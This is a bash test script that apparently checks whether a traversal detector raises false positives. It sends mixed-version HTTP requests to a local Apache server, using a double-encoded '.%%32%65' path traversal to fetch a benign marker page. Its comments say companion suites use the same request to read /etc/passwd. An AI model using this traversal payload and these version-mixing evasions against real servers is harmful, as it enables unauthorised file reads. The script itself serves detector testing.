#!/bin/bash
# FALSE-POSITIVE suite: apply the same technique as the leak suites — mixing
# HTTP versions on one connection (1.1 / 1.0 / tolerated fake versions) — but
# serve a benign TEST PAGE instead of /etc/passwd. The test page (fptest.html,
# placed in the Apache webroot) carries the marker "FPTEST" and no "root:x:"
# line. A technique-based detector that flags the mixed-version pattern would
# raise a FALSE POSITIVE on benign content: expected no leak, actual leak of the
# benign page.
set -u
DIR=test_fp
mkdir -p "$DIR"
. ./testlib.sh
ensure_apache

TARGET="/icons/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/usr/local/apache2/htdocs/fptest.html"

# fp_case <name> <builder...> — runs the raw request stream and asserts the
# benign test page is served (expected leak=no).
fp_case() {
    local name="$1"; shift
    local log="$DIR/$name.log"
    { "$@"; } | tee "$DIR/$name.req" | net_send "$log" > "$log" 2>&1
    check "$name" "$log" no
}

# Override check(): "leak" = the benign test page was served (marker FPTEST
# present AND no root:x:). All cases assert expected leak=no, so the confusion
# matrix classifies them as false_positive. Also appends one analysis row to
# the category results.csv.
check() {
    local name="$1"; local log="$2"
    local leak=no
    if grep -q "FPTEST" "$log" && ! grep -q "root:x:" "$log"; then
        leak=yes
    fi
    local res=FAIL reason
    if [ "$leak" = "yes" ]; then
        res=PASS
        echo "PASS: $name (leak=yes expected leak=no)"
        PASS=$((PASS+1))
        reason="false positive: benign test page served (marker FPTEST present, no /etc/passwd)"
    else
        echo "FAIL: $name (expected leak=no, got $leak)"
        FAIL=$((FAIL+1))
        reason="no false positive: benign test page not served (FPTEST marker absent)"
    fi
    csv_row "$name" "$log" no "$leak" "$res" "$reason"
}

evasion "1. HTTP/1.1 clean then HTTP/1.0 test-page traversal"
fp_mixed() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\n\r\n' "$TARGET" "$PORT"
}
fp_case fp1_http11_then_http10 fp_mixed

evasion "2. HTTP/1.0 single request to the test page"
fp_10() { printf 'GET %s HTTP/1.0\r\nHost: localhost:%s\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp2_http10_single fp_10

evasion "3. HTTP/9.9 tolerated, serves the test page"
fp_99() { printf 'GET %s HTTP/9.9\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$TARGET" "$PORT"; }
fp_case fp3_http99_tolerated fp_99

evasion "4. HTTP/1.2 tolerated in a pipeline, test page in the middle"
fp_12() {
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$PORT"
    printf 'GET %s HTTP/1.2\r\nHost: localhost:%s\r\nConnection: keep-alive\r\n\r\n' "$TARGET" "$PORT"
    printf 'GET / HTTP/1.1\r\nHost: localhost:%s\r\nConnection: close\r\n\r\n' "$PORT"
}
fp_case fp4_http12_middle fp_12

finish